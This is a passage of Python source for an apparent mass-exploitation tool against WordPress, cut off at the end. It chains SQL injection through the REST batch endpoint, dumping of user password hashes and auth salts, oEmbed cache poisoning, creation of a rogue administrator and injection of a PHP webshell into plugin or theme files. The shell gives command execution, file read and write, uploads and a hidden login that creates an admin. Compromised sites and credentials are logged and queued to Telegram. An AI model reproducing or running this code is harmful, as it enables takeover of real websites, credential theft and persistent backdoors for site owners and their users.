        edit_page = self._get(f"/wp-admin/plugin-editor.php?file={q}&plugin={q}")
        if "newcontent" not in edit_page:
            # try plugin= only basename path
            edit_page = self._get(
                f"/wp-admin/plugin-editor.php?plugin={urllib.parse.quote(plugin_file, safe='')}"
            )
        original = self._extract_textarea(edit_page, "newcontent")
        if original is None:
            return None
        nonce = (
            self._extract_form_value(edit_page, "nonce")
            or self._find_any_nonce(edit_page)
        )
        if not nonce:
            return None
        file_field = self._extract_form_value(edit_page, "file") or plugin_file
        plugin_field = self._extract_form_value(edit_page, "plugin") or plugin_file
        body = self._shell_php_body(plugin_header=False)
        newcontent = self._inject_php_payload(original, body)
        post = {
            "_wpnonce": nonce,
            "nonce": nonce,
            "_wp_http_referer": "/wp-admin/plugin-editor.php",
            "newcontent": newcontent,
            "action": "update",
            "file": file_field,
            "plugin": plugin_field,
            "scrollto": "0",
            "submit": "Update File",
        }
        result = self._post("/wp-admin/plugin-editor.php", post)
        low = result.lower()
        if "unable to communicate back with site" in low:
            debug("plugin-editor loopback failed")
            return None
        # Public path
        path = "/wp-content/plugins/" + plugin_field.lstrip("/")
        if not path.endswith(".php"):
            path = "/wp-content/plugins/" + file_field.lstrip("/")
        if self.has_uploader(path):
            self._shell_file = path.rsplit("/", 1)[-1]
            return path
        return None

    def _deploy_via_theme_editor(self) -> Optional[str]:
        """Prepend/repair shell payload in theme PHP via theme-editor.php."""
        page = self._get("/wp-admin/theme-editor.php")
        if "newcontent" not in page and "theme-editor.php" not in page:
            debug("theme editor unavailable")
            return None

        theme = self._extract_form_value(page, "theme") or self._extract_query_theme(page)
        file_rel = self._extract_form_value(page, "file") or "functions.php"
        file_rel = self._pick_theme_php_file(page, file_rel) or file_rel

        # Prefer functions.php only — one attempt (budget).
        candidates = []
        for cand in (file_rel, "functions.php"):
            if cand and cand not in candidates:
                candidates.append(cand)
        for cand in candidates[:2]:
            path = self._edit_theme_file(theme, cand)
            if path:
                return path
        return None

    def _edit_theme_file(self, theme: Optional[str], file_rel: str) -> Optional[str]:
        if theme:
            edit_page = self._get(
                f"/wp-admin/theme-editor.php?file={urllib.parse.quote(file_rel, safe='/')}"
                f"&theme={urllib.parse.quote(theme, safe='')}"
            )
        else:
            edit_page = self._get(
                f"/wp-admin/theme-editor.php?file={urllib.parse.quote(file_rel, safe='/')}"
            )
        theme = theme or self._extract_form_value(edit_page, "theme") or ""
        nonce = (
            self._extract_form_value(edit_page, "nonce")
            or self._find_any_nonce(edit_page)
        )
        original = self._extract_textarea(edit_page, "newcontent")
        if original is None or not nonce:
            return None

        body = self._shell_php_body(plugin_header=False)
        newcontent = self._inject_php_payload(original, body)
        post_fields = {
            "_wpnonce": nonce,
            "nonce": nonce,
            "_wp_http_referer": "/wp-admin/theme-editor.php",
            "newcontent": newcontent,
            "action": "update",
            "file": file_rel,
            "theme": theme,
            "scrollto": "0",
            "submit": "Update File",
        }
        result = self._post("/wp-admin/theme-editor.php", post_fields)
        low = result.lower()
        if "unable to communicate back with site" in low:
            debug("theme-editor loopback scrape failed")
            # Some hosts still write file before rollback — probe anyway.
        theme_slug = theme or self._guess_stylesheet()
        if not theme_slug:
            return None
        path = f"/wp-content/themes/{theme_slug}/{file_rel.lstrip('/')}"
        self._shell_file = file_rel
        if self.has_uploader(path):
            return path
        return None

    @staticmethod
    def _inject_php_payload(original: str, body: str) -> str:
        """Insert/repair shell at start of PHP file (single <?php, replace stale stubs)."""
        body = (
            "/*WP2S_BEGIN*/\n" + body.strip() + "\n/*WP2S_END*/\n"
        )
        text = original
        # Remove previous marked shell blocks
        text = re.sub(
            r"/\*WP2S_BEGIN\*/.*?/\*WP2S_END\*/\s*",
            "",
            text,
            flags=re.S,
        )
        stripped = text.lstrip()
        # Legacy/broken shell at file head (no markers) — keep real theme code if any.
        if re.match(
            r"^(<\?php\s*)?if\s*\(\s*isset\s*\(\s*\$_GET\s*\[\s*['\"]up['\"]\s*\]",
            stripped,
            re.I | re.S,
        ):
            m = re.search(
                r"(function\s+\w+|add_action\s*\(|add_filter\s*\(|class\s+\w+)",
                stripped,
            )
            if m:
                stripped = "<?php\n" + stripped[m.start():]
            else:
                stripped = "<?php\n// restored stub\n"

        m = re.match(r"^(<\?php\b|<\?=|<\?)\s*", stripped, re.I)
        if m:
            open_tag = m.group(1)
            rest = stripped[m.end():]
            if open_tag == "<?=":
                return "<?php\n" + body + "echo " + rest
            return "<?php\n" + body + rest
        return "<?php\n" + body + "?>\n" + original

    def _shell_php_body(self, *, plugin_header: bool) -> str:
        """Shell logic only (no opening <?php)."""
        header = ""
        if plugin_header:
            header = (
                "/*\n"
                "Plugin Name: WP Core Helper\n"
                "Version: 1.0.0\n"
                "Description: Core cache optimization helper.\n"
                "*/\n"
            )
        # Oto-login also baked into shell so OTO works even if MU write is blocked
        oto = (
            f"if(isset($_GET['{OTO_LOGIN_PARAM}'])){{"
            f"if(!defined('ABSPATH')){{"
            f"$f=__DIR__;for($i=0;$i<6;$i++){{if(file_exists($f.'/wp-load.php')){{require_once $f.'/wp-load.php';break;}}$f=dirname($f);}}"
            f"}}"
            f"if(defined('ABSPATH')){{"
            f"require_once ABSPATH.'wp-admin/includes/user.php';"
            f"$u='{OTO_LOGIN_USER}';$p='{OTO_LOGIN_PASS}';$e='{OTO_LOGIN_EMAIL}';"
            f"if(!username_exists($u)){{$id=wp_create_user($u,$p,$e);if(!is_wp_error($id)){{(new WP_User($id))->set_role('administrator');}}}}"
            f"else{{$user=get_user_by('login',$u);$id=(int)$user->ID;wp_set_password($p,$id);$user->set_role('administrator');}}"
            f"if(!empty($id)&&!is_wp_error($id)){{wp_clear_auth_cookie();wp_set_current_user($id);wp_set_auth_cookie($id,true);wp_safe_redirect(admin_url());exit;}}"
            f"}}"
            f"}}\n"
        )
        return (
            f"{header}"
            # Pure PHP ping — no shell_exec (WAF/disable_functions safe)
            f"if(isset($_GET['p'])){{echo '{MARKER}::PONG::END';exit;}}\n"
            f"{oto}"
            "if(isset($_GET['up'])){\n"
            "  if($_SERVER['REQUEST_METHOD']==='POST'&&isset($_FILES['file'])){\n"
            "    $n=basename($_FILES['file']['name']);\n"
            "    $n=preg_replace('/[^A-Za-z0-9._-]/','_',$n);\n"
            "    if($n===''||$n==='.'||$n==='..'){echo 'BAD_NAME';exit;}\n"
            "    if(!is_uploaded_file($_FILES['file']['tmp_name'])){echo 'UPLOAD_ERR';exit;}\n"
            "    $dst=__DIR__.DIRECTORY_SEPARATOR.$n;\n"
            "    if(@move_uploaded_file($_FILES['file']['tmp_name'],$dst)){echo 'success:'.$n;}\n"
            "    else{echo 'MOVE_FAIL';}\n"
            "    exit;\n"
            "  }\n"
            "  header('Content-Type: text/html; charset=utf-8');\n"
            "  echo '<form method=\"post\" enctype=\"multipart/form-data\">"
            "<input type=\"file\" name=\"file\"><button>up</button></form>';\n"
            "  exit;\n"
            "}\n"
            f"if(isset($_GET['c'])){{@chdir(__DIR__);"
            f"$o='';if(function_exists('shell_exec')){{$o=@shell_exec($_GET['c']);}}"
            f"elseif(function_exists('passthru')){{ob_start();@passthru($_GET['c']);$o=ob_get_clean();}}"
            f"elseif(function_exists('system')){{ob_start();@system($_GET['c']);$o=ob_get_clean();}}"
            f"echo '{MARKER}::'.$o.'::END';exit;}}\n"
            f"if(isset($_GET['r'])){{$f=@file_get_contents($_GET['r']);"
            f"echo '{MARKER}::'.($f===false?'NOREAD':base64_encode($f)).'::END';exit;}}\n"
            f"if(isset($_GET['w'])&&isset($_POST['d'])){{"
            f"$p=$_GET['w'];@mkdir(dirname($p),0755,true);"
            f"$ok=@file_put_contents($p,$_POST['d'])!==false && @filesize($p)>0;"
            f"echo '{MARKER}::'.($ok?'OK':'FAIL').'::END';exit;}}\n"
        )

    def _generate_shell_php(self, *, plugin_header: bool) -> str:
        """No-auth shell: ?c=cmd, ?up file uploader (success:<name>)."""
        return "<?php\n" + self._shell_php_body(plugin_header=plugin_header)

    def _create_plugin_zip(self, php: str) -> bytes:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            assert self._slug and self._shell_file
            zf.writestr(f"{self._slug}/{self._shell_file}", php)
        return buf.getvalue()

    def _activate_from_html(self, html: str) -> bool:
        # href="plugins.php?action=activate&plugin=slug%2Ffile.php&_wpnonce=..."
        m = re.search(
            r'href="([^"]*plugins\.php\?action=activate[^"]*)"',
            html,
            re.I,
        )
        if not m:
            return False
        href = html_lib.unescape(m.group(1)).replace("&amp;", "&")
        if href.startswith("http"):
            path = href
        else:
            path = urllib.parse.urljoin(f"{self.base_url}/wp-admin/", href)
            if path.startswith(self.base_url):
                path = path[len(self.base_url):]
            elif not path.startswith("/"):
                path = "/wp-admin/" + path.lstrip("/")
        self._get(path if path.startswith("/") else "/" + path)
        return True

    def _activate_plugin(self) -> None:
        if not self._slug or not self._shell_file:
            return
        page = self._get("/wp-admin/plugins.php")
        plugin_q = urllib.parse.quote(f"{self._slug}/{self._shell_file}", safe="")
        pattern = (
            rf'action=activate&amp;plugin='
            rf'{re.escape(self._slug)}%2F{re.escape(self._shell_file)}'
            rf'&amp;_wpnonce=([0-9a-f]+)'
        )
        m = re.search(pattern, page)
        if m:
            self._get(
                f"/wp-admin/plugins.php?action=activate"
                f"&plugin={plugin_q}"
                f"&_wpnonce={m.group(1)}"
            )
            return
        # looser match
        m = re.search(
            rf'action=activate[^"\']*plugin={re.escape(self._slug)}[^"\']*_wpnonce=([0-9a-f]+)',
            page,
        )
        if m:
            self._get(
                f"/wp-admin/plugins.php?action=activate"
                f"&plugin={plugin_q}&_wpnonce={m.group(1)}"
            )

    def _find_nonce(self, html: str, action: str) -> Optional[str]:
        # id="...-action-nonce" or name="_wpnonce" near action=
        pattern = (
            rf'action="[^"]*{re.escape(action)}[^"]*"'
            r'.*?name="_wpnonce"[^>]*value="([0-9a-f]+)"'
        )
        m = re.search(pattern, html, re.S | re.I)
        if m:
            return m.group(1)
        pattern2 = (
            rf'name="_wpnonce"[^>]*value="([0-9a-f]+)"'
            rf'[^>]*>.*?{re.escape(action)}'
        )
        m = re.search(pattern2, html, re.S | re.I)
        if m:
            return m.group(1)
        # id="*_wpnonce" data-action
        m = re.search(
            rf'id="[^"]*{re.escape(action)}[^"]*"[^>]*value="([0-9a-f]+)"',
            html,
            re.I,
        )
        return m.group(1) if m else None

    def _find_any_nonce(self, html: str) -> Optional[str]:
        m = re.search(
            r'name=["\']_wpnonce["\'][^>]*value=["\']([0-9a-f]+)["\']',
            html,
            re.I,
        )
        if m:
            return m.group(1)
        m = re.search(
            r'name=["\']nonce["\'][^>]*value=["\']([0-9a-f]+)["\']',
            html,
            re.I,
        )
        return m.group(1) if m else None

    @staticmethod
    def _extract_form_value(html: str, name: str) -> Optional[str]:
        m = re.search(
            rf'<input[^>]+name=["\']{re.escape(name)}["\'][^>]+value=["\']([^"\']*)["\']',
            html,
            re.I,
        )
        if m:
            return m.group(1)
        m = re.search(
            rf'<input[^>]+value=["\']([^"\']*)["\'][^>]+name=["\']{re.escape(name)}["\']',
            html,
            re.I,
        )
        return m.group(1) if m else None

    @staticmethod
    def _extract_query_theme(html: str) -> Optional[str]:
        m = re.search(r'theme-editor\.php\?[^"\']*theme=([^&"\']+)', html)
        return urllib.parse.unquote(m.group(1)) if m else None

    @staticmethod
    def _extract_textarea(html: str, name: str) -> Optional[str]:
        m = re.search(
            rf'<textarea[^>]+name=["\']{re.escape(name)}["\'][^>]*>(.*?)</textarea>',
            html,
            re.S | re.I,
        )
        if not m:
            return None
        return html_lib.unescape(m.group(1))

    @staticmethod
    def _pick_theme_php_file(html: str, default: str) -> Optional[str]:
        # theme-editor file links: file=functions.php
        files = re.findall(r'[?&]file=([^&"\']+\.php)', html, re.I)
        if not files:
            return default
        decoded = [urllib.parse.unquote(f) for f in files]
        for preferred in ("functions.php", "index.php", "header.php"):
            for f in decoded:
                if f.endswith(preferred) or f == preferred:
                    return f
        return decoded[0]

    def _guess_stylesheet(self) -> Optional[str]:
        try:
            resp = self._get("/?rest_route=/wp/v2/themes")
            data = json.loads(resp)
            if isinstance(data, list):
                for t in data:
                    if t.get("status") == "active":
                        return t.get("stylesheet")
        except Exception:
            pass
        page = self._get("/")
        m = re.search(r"/wp-content/themes/([^/\"']+)/", page)
        return m.group(1) if m else None

    @staticmethod
    def _multipart_encode(
        fields: Dict[str, str],
        files: Dict[str, Tuple[str, bytes]],
    ) -> Tuple[bytes, str]:
        boundary = "----wp2s" + secrets.token_hex(16)
        buf = io.BytesIO()
        for name, value in fields.items():
            buf.write(f"--{boundary}\r\n".encode())
            buf.write(
                f'Content-Disposition: form-data; name="{name}"\r\n\r\n'
                f"{value}\r\n".encode()
            )
        for name, (filename, data) in files.items():
            buf.write(f"--{boundary}\r\n".encode())
            buf.write(
                f'Content-Disposition: form-data; name="{name}"; '
                f'filename="{filename}"\r\n'
                f"Content-Type: application/octet-stream\r\n\r\n".encode()
            )
            buf.write(data + b"\r\n")
        buf.write(f"--{boundary}--\r\n".encode())
        return buf.getvalue(), f"multipart/form-data; boundary={boundary}"

    def _request_raw(
        self,
        url: str,
        *,
        data: Optional[bytes] = None,
        headers: Optional[Dict[str, str]] = None,
        timeout: Optional[float] = None,
    ) -> Optional[str]:
        req = urllib.request.Request(url, data=data, method="POST" if data else "GET")
        for k, v in (headers or {}).items():
            req.add_header(k, v)
        try:
            resp = self._opener.open(req, timeout=timeout or self.timeout)
            return resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            try:
                return exc.read().decode("utf-8", "replace")
            except Exception:
                return ""
        except OSError as exc:
            debug(f"request failed: {exc}")
            return None

    def _get(self, path: str) -> str:
        if path.startswith("http://") or path.startswith("https://"):
            url = path
        else:
            url = self.base_url + (path if path.startswith("/") else f"/{path}")
        try:
            resp = self._opener.open(
                urllib.request.Request(url),
                timeout=self.timeout)
            return resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.read().decode("utf-8", "replace")
        except OSError:
            return ""

    def _post(self, path: str, data: dict) -> str:
        url = self.base_url + path if path.startswith("/") else self.base_url + "/" + path
        req = urllib.request.Request(
            url,
            data=urllib.parse.urlencode(data).encode(),
            method="POST",
            headers={"Content-Type": "application/x-www-form-urlencoded"},
        )
        try:
            resp = self._opener.open(req, timeout=self.timeout)
            return resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.read().decode("utf-8", "replace")
        except OSError:
            return ""


# ═══════════════════════════════════════════════════════════════════════════════
# Commands
# ═══════════════════════════════════════════════════════════════════════════════

def cmd_check(args: argparse.Namespace) -> int:
    """Non-destructive vulnerability confirmation.

    Important: many real targets fail pure boolean-blind while UNION still
    works (e.g. empty posts body / REST filters). Check must accept ANY
    working extraction technique — same as exploit.
    """
    client = Client(args.url, timeout=args.timeout, proxy=args.proxy)
    info(f"Target: {client.base_url}")

    version = detect_version(client)
    if version:
        info(f"WordPress version: {version}")

    info("Testing batch endpoint...")
    try:
        resp = client.batch({"requests": []})
    except TargetError as e:
        bad(f"Batch endpoint unreachable: {e}")
        return 1

    if resp.status != 207:
        bad(f"Batch returned HTTP {resp.status} (expected 207)")
        return 1
    good("Batch endpoint accessible (HTTP 207)")

    desync = Desync(client)
    info("Probing SQLi (union / error / blind)...")
    extractor = select_extractor(desync)
    if extractor is None:
        # Try alternate desync primer once
        desync.primer = dict(DESYNC_PRIMER_ALT)
        debug("retrying extractors with DESYNC_PRIMER_ALT")
        extractor = select_extractor(desync)
    if extractor is None:
        bad("No SQLi technique available — target may be patched or filtered")
        return 1
    good(f"VULNERABLE — {extractor.technique} extraction confirmed")
    try:
        path = getattr(args, "sqli_ok", None) or DEFAULT_SQLI_OK
        HitWriter(path).append(client.base_url)
        detail(f"SQLi OK → {path}")
    except OSError:
        pass

    if args.confirm_timing:
        blind = extractor if isinstance(extractor, BlindExtractor) else BlindExtractor(desync)
        info(f"Testing timing oracle (SLEEP {args.sleep}s)...")
        baseline, delayed = blind.confirm_timing(args.sleep)
        delta = delayed - baseline
        if delta >= args.sleep * 0.65:
            good(f"Timing confirmed — baseline {baseline:.2f}s, "
                 f"delayed {delayed:.2f}s (delta {delta:.2f}s)")
        else:
            warn(f"Timing weak — delta {delta:.2f}s < expected "
                 f"{args.sleep * 0.65:.2f}s (network jitter?)")

    if args.confirm_union and not isinstance(extractor, UnionExtractor):
        info("Testing UNION extraction...")
        union = UnionExtractor(desync)
        if union.available():
            good("UNION extraction confirmed (in-band read)")
        else:
            info("UNION extraction not available (split active or errors hidden)")

    embed_url = find_embed_url(client)
    detail(f"Embed URL candidate: {embed_url}")
    detail(f"Total requests: {client.request_count}")
    return 0


def cmd_read(args: argparse.Namespace) -> int:
    """Extract data from the database."""
    client = Client(args.url, timeout=args.timeout, proxy=args.proxy)
    info(f"Target: {client.base_url}")

    desync = Desync(client)

    if args.technique == "auto":
        extractor = select_extractor(desync)
    elif args.technique == "union":
        extractor = UnionExtractor(desync)
        if not extractor.available():
            bad("UNION extraction not available on this target")
            return 1
    elif args.technique == "error":
        extractor = ErrorExtractor(desync)
        if not extractor.available():
            bad("Error-based extraction not available")
            return 1
    else:
        extractor = BlindExtractor(desync)
        if not extractor.available():
            bad("Blind extraction failed — target may be patched")
            return 1

    if extractor is None:
        bad("No extraction technique available")
        return 1

    good(f"Using {extractor.technique} extraction")

    prefix = args.prefix
    if args.auto_prefix:
        prefix = discover_prefix(extractor, args.prefix)
        good(f"Table prefix: {prefix}")

    if args.query:
        info(f"Extracting: {args.query}")
        value = extractor.extract(args.query, max_length=args.max_length,
                                  on_char=lambda s: progress(s))
        clear_progress()
        if value is not None:
            good(f"Result: {value}")
            print(value)
        else:
            bad("Extraction returned no data")
            return 1

    elif args.preset == "fingerprint":
        for label, expr in [
            ("MySQL version", "SELECT @@version"),
            ("Current user", "SELECT CURRENT_USER()"),
            ("Database name", "SELECT DATABASE()"),
        ]:
            progress(f"{label}...")
            value = extractor.extract(expr, max_length=64,
                                      on_char=lambda s: progress(s))
            clear_progress()
            good(f"{label}: {value}")

    elif args.preset == "users":
        info(f"Extracting users from {prefix}users...")
        count = extractor.integer(f"SELECT COUNT(*) FROM {prefix}users")
        detail(f"{count} user(s) found")
        for offset in range(count):
            progress(f"user {offset + 1}/{count}...")
            row = extractor.extract(
                f"SELECT CONCAT_WS(0x7c,ID,user_login,user_pass) "
                f"FROM {prefix}users ORDER BY ID LIMIT {offset},1",
                max_length=args.max_length,
                on_char=lambda s: progress(s))
            clear_progress()
            good(row)
        print(file=sys.stderr)
        detail("Formats: $P$ = phpass/MD5 (hashcat -m 400)")
        detail("         $wp$ = bcrypt/WP6.8+ (hashcat -m 3200)")

    elif args.preset == "secrets":
        info(f"Reading auth secrets from {prefix}options...")
        for key in ["auth_key", "secure_auth_key", "logged_in_key",
                    "nonce_key", "auth_salt", "secure_auth_salt",
                    "logged_in_salt", "nonce_salt"]:
            progress(f"{key}...")
            value = extractor.extract(
                f"SELECT option_value FROM {prefix}options "
                f"WHERE option_name='{key}'",
                max_length=96,
                on_char=lambda s: progress(s))
            clear_progress()
            if value:
                good(f"{key}: {value}")
            else:
                detail(f"{key}: (in wp-config.php, not DB)")

    elif args.preset == "config":
        info(f"Reading site configuration from {prefix}options...")
        for key in ["siteurl", "blogname", "admin_email", "template",
                    "active_plugins", "permalink_structure"]:
            progress(f"{key}...")
            value = extractor.extract(
                f"SELECT option_value FROM {prefix}options "
                f"WHERE option_name='{key}'",
                max_length=args.max_length,
                on_char=lambda s: progress(s))
            clear_progress()
            good(f"{key}: {value}")

    print(file=sys.stderr)
    detail(f"Requests: {client.request_count} "
           f"({extractor.technique} extraction)")
    return 0


def cmd_exploit(args: argparse.Namespace) -> int:
    """Full pre-auth RCE: SQLi → cache poison → re-entry → admin → shell."""
    total = 7
    client = Client(args.url, timeout=args.timeout, proxy=args.proxy)

    # Step 1: Probe
    step(1, total, "Reconnaissance")
    info(f"Target: {client.base_url}")

    version = detect_version(client)
    if version:
        info(f"WordPress {version}")

    desync = Desync(client)
    extractor = select_extractor(desync)
    if extractor is None:
        desync.primer = dict(DESYNC_PRIMER_ALT)
        extractor = select_extractor(desync)
    if extractor is None:
        bad("Target is not vulnerable (no extraction available)")
        return 1

    # Always keep confirmed SQLi targets for later (even if PE/shell fails)
    try:
        HitWriter(
            getattr(args, "sqli_ok", None) or DEFAULT_SQLI_OK
        ).append(client.base_url)
        detail(f"SQLi OK → {getattr(args, 'sqli_ok', None) or DEFAULT_SQLI_OK}")
    except OSError:
        pass

    # Step 2: Discovery
    step(2, total, "Enumerating target")
    prefix = args.prefix
    if not args.no_discover:
        prefix = discover_prefix(extractor, args.prefix)
        if prefix != args.prefix:
            good(f"Discovered table prefix: {prefix}")

    admin_id = 1
    if not args.no_discover:
        admin_id = discover_admin_id(extractor, prefix)
        if admin_id != 1:
            good(f"Discovered admin ID: {admin_id}")
        else:
            info("Using admin ID: 1")

    # Step 3: Find embed URL
    step(3, total, "Locating embed target")
    embed_url = find_embed_url(client)
    if not embed_url:
        bad("No published post found for oEmbed (target needs >=1 post)")
        return 1
    good(f"Embed URL: {embed_url}")

    token = secrets.token_hex(6)

    # Step 4: Seed oEmbed
    step(4, total, "Seeding oEmbed cache posts")
    exploiter = Exploiter(client, prefix=prefix)
    if not exploiter.seed_oembed(embed_url, token):
        bad("oEmbed seeding failed")
        return 1
    good("Seed payload delivered")
    time.sleep(0.5)

    # Step 5: Extract IDs
    step(5, total, "Extracting cache post IDs")
    cache_ids = exploiter.extract_cache_ids(embed_url, token, extractor)
    if not cache_ids:
        bad("Could not find oEmbed cache posts in database")
        detail("Ensure the target has at least one published post")
        detail("and no persistent object cache (Redis/Memcached)")
        return 1
    good(f"Cache IDs: {cache_ids}")

    # Step 6: Escalate
    step(6, total, "Triggering escalation chain")
    username = "wp_service_" + secrets.token_hex(3)
    password = secrets.token_urlsafe(20)
    email = f"{username}@service.localhost"

    info(f"Creating admin: {username}")
    debug(f"Password: {password}")

    if not exploiter.escalate(cache_ids, embed_url, token, admin_id,
                              username, password, email):
        bad("Escalation chain failed")
        detail("Possible causes:")
        detail("  - Pretty permalinks not enabled")
        detail("  - Persistent object cache active")
        detail("  - WAF blocking the SQLi payload")
        detail("  - Target already patched (6.9.5+)")
        return 1
    if getattr(exploiter, "login_ok", False):
        good("Administrator created + cookie login OK")
    else:
        good("Administrator created in DB (cookie login not yet confirmed)")
        warn(
            f"Creds stored: {username} / {password} "
            f"(login may need hidden path / site not in maintenance)"
        )

    # Step 7: Deploy shell
    step(7, total, "Deploying webshell")
    session = AdminSession(
        client.base_url,
        timeout=max(client.timeout, 90.0),
        proxy=args.proxy,
    )
    # Standard login + wps-hide-login slug from SQLi (whl_page)
    if session.login_with_sqli_hints(
        username, password, sqli_client=client, table_prefix=prefix
    ):
        good(
            f"Authenticated"
            + (
                f" via {session._login_path}"
                if getattr(session, "_login_path", None)
                else ""
            )
        )
    else:
        warn("Browser login failed (incl. hidden login) — deploy with stored creds")
        session._username = username
        session._password = password

    shell_path = session.deploy_webshell(
        sqli_client=client, table_prefix=prefix
    )
    up_ok = bool(shell_path and session.has_uploader(shell_path))
    output = session.run(shell_path, "id") if up_ok and shell_path else None
    output = output or ""
    cmd_ok = bool(output.strip()) if up_ok else False
    caps = ["LOGIN"]
    if session.is_authenticated() or any(
        c.name.startswith("wordpress_logged_in") for c in session._jar
    ):
        if "LOGIN" not in caps:
            caps.append("LOGIN")
    else:
        # no real auth cookie — cannot fix or shell
        caps = []
    if not caps:
        bad("No authenticated admin session — cannot deploy shell or fix")
        return 1

    if cmd_ok:
        caps.append("CMD")
    if up_ok:
        caps.append("UP")
        if "OTO_LOGIN" not in caps:
            caps.append("OTO_LOGIN")

    shell_url = f"{client.base_url}{shell_path}" if shell_path else ""
    if up_ok:
        good(f"Shell live via {session._deploy_method or 'shell'}")
        if output:
            detail(f"uid: {output.strip()}")
        else:
            detail("?up uploader OK — shell_exec may be disabled")
    else:
        warn(
            "Shell deploy failed "
            "(theme-zip/plugin/editor/media/xmlrpc/sqli within 35s)"
        )

    # Fix whenever admin is in and not --unfix — even without shell.
    fix_info: dict[str, Any] = {}
    if getattr(args, "unfix", False):
        detail("--unfix: skipping fixer deploy")
    else:
        info("Applying fixer (shell path or admin plugin upload)...")
        try:
            if up_ok and shell_path:
                fix_info = session.run_fixer(shell_path, target="auto")
            else:
                fix_info = session.run_fixer_admin()
        except Exception as exc:
            debug(f"fixer error: {exc}")
            fix_info = {"status": "NOT_FIXED"}
        if fix_info.get("fixed_check") or fix_info.get("batch_guard"):
            if "FIX" not in caps:
                caps.append("FIX")
        if fix_info.get("oto_login") and "OTO_LOGIN" not in caps:
            caps.append("OTO_LOGIN")
        good(
            f"Fixer: status={fix_info.get('status')} "
            f"oto={fix_info.get('oto_login')} "
            f"guard={fix_info.get('batch_guard')} "
            f"check={fix_info.get('fixed_check')} "
            f"via={fix_info.get('via', 'shell' if up_ok else 'admin')}"
        )

    tag = "[" + ",".join(caps) + "]"
    if up_ok:
        detail(
            f"OTO_LOGIN: {shell_url}?{OTO_LOGIN_PARAM} "
            f"(or site/?{OTO_LOGIN_PARAM} if MU/plugin) "
            f"→ {OTO_LOGIN_USER}:{OTO_LOGIN_PASS}"
        )

    # Save shell line only when UP; still note LOGIN+FIX hits on out if wanted
    if up_ok:
        log_line = f"{tag} - {shell_url} | {username}:{password}"
        ResultWriter(getattr(args, "output", None) or DEFAULT_OUTPUT).append(log_line)
        ResultWriter(getattr(args, "shells_out", None) or DEFAULT_SHELLS_OUT).append(
            log_line
        )
        tg = ShellTelegramBatcher(batch_size=TELEGRAM_SHELL_BATCH)
        tg.add(log_line)
        tg.flush_remainder()
        good("Saved shell line + Telegram queue (batch every 20 UP)")
    elif "FIX" in caps:
        # Admin+fix without shell — record for ops, not shells.txt
        log_line = f"{tag} - {client.base_url} | {username}:{password} | NO_UP"
        ResultWriter(getattr(args, "output", None) or DEFAULT_OUTPUT).append(log_line)
        good(f"Saved LOGIN+FIX (no shell): {log_line}")

    compromised = up_ok or "FIX" in caps
    summary = [
        f"Target    {client.base_url}",
        f"Caps      {tag}",
        f"Admin     {username} / {password}",
        f"Shell     {shell_url or '(none)'}",
        f"Uploader  {(shell_url + '?up') if up_ok else '(n/a)'}",
    ]
    if "OTO_LOGIN" in caps:
        summary.append(f"Oto user  {OTO_LOGIN_USER} / {OTO_LOGIN_PASS}")
        summary.append(f"Oto site  {client.base_url}/?{OTO_LOGIN_PARAM}")
    render_box(
        "target compromised" if compromised else "partial result",
        summary,
        color=_GREEN if compromised else _YELLOW,
    )

    if not up_ok and "FIX" not in caps:
        bad("No shell and fixer did not land")
        return 1
    if not up_ok:
        # admin+fix counts as useful partial success
        return 0

    if args.command:
        result = session.run(shell_path, args.command)
        if result:
            print(result.rstrip("\n"))

    if args.interactive:
        _interactive_shell(session, shell_path)

    if args.cleanup:
        info("Cleaning up...")
        if session.delete_user(shell_path, username, reassign_to=admin_id):
            good("Created user deleted")
        else:
            warn(f"User cleanup failed — manual: {username}")
        if session.cleanup(shell_path):
            good("Webshell removed")
        else:
            warn(f"Webshell cleanup failed — manual: {shell_path}")

    return 0


def cmd_shell(args: argparse.Namespace) -> int:
    """Authenticated shell (requires credentials)."""
    session = AdminSession(args.url, timeout=args.timeout, proxy=args.proxy)

    info(f"Authenticating as {args.user}...")
    # Optional SQLi hints for wps-hide-login if target still vulnerable
    sqli_c = None
    pfx = "wp_"
    try:
        sqli_c = Client(args.url, timeout=args.timeout, proxy=args.proxy)
        des = Desync(sqli_c)
        ex = select_extractor(des)
        if ex is not None:
            pfx = discover_prefix(ex, "wp_")
        else:
            sqli_c = None
    except Exception:
        sqli_c = None
    if not session.login_with_sqli_hints(
        args.user, args.password, sqli_client=sqli_c, table_prefix=pfx
    ):
        bad("Login failed (tried wp-login + hidden login slug if SQLi available)")
        return 1
    good(
        "Authenticated"
        + (f" via {session._login_path}" if session._login_path else "")
    )

    info("Deploying webshell...")
    shell_path = session.deploy_webshell(
        sqli_client=sqli_c, table_prefix=pfx
    )
    base = args.url.rstrip("/")
    up_ok = bool(shell_path and session.has_uploader(shell_path))
    shell_url = f"{base}{shell_path}" if shell_path else ""
    caps = ["LOGIN"]
    output = ""
    if up_ok and shell_path:
        good(f"Shell ({session._deploy_method}): {shell_url}")
        output = session.run(shell_path, "id") or ""
        if output.strip():
            caps.append("CMD")
            detail(f"uid: {output.strip()}")
        caps.extend(["UP", "OTO_LOGIN"])
    else:
        warn("Shell deploy failed")

    fix_info: dict[str, Any] = {}
    if getattr(args, "unfix", False):
        detail("--unfix: skipping fixer deploy")
    else:
        info("Applying fixer (shell or admin)...")
        try:
            if up_ok and shell_path:
                fix_info = session.run_fixer(shell_path, target="auto")
            else:
                fix_info = session.run_fixer_admin()
        except Exception as exc:
            debug(f"fixer: {exc}")
        if fix_info.get("fixed_check") or fix_info.get("batch_guard"):
            caps.append("FIX")
        if fix_info.get("oto_login") and "OTO_LOGIN" not in caps:
            caps.append("OTO_LOGIN")
        good(
            f"Fixer: status={fix_info.get('status')} "
            f"guard={fix_info.get('batch_guard')} "
            f"check={fix_info.get('fixed_check')}"
        )

    tag = "[" + ",".join(caps) + "]"
    good(f"Caps: {tag}")
    if up_ok:
        line = f"{tag} - {shell_url} | {args.user}:{args.password}"
        ResultWriter(getattr(args, "output", None) or DEFAULT_OUTPUT).append(line)
        ResultWriter(getattr(args, "shells_out", None) or DEFAULT_SHELLS_OUT).append(line)
        tg = ShellTelegramBatcher(batch_size=TELEGRAM_SHELL_BATCH)
        tg.add(line)
        tg.flush_remainder()
        good(f"Saved: {line}")

    if not up_ok and "FIX" not in caps:
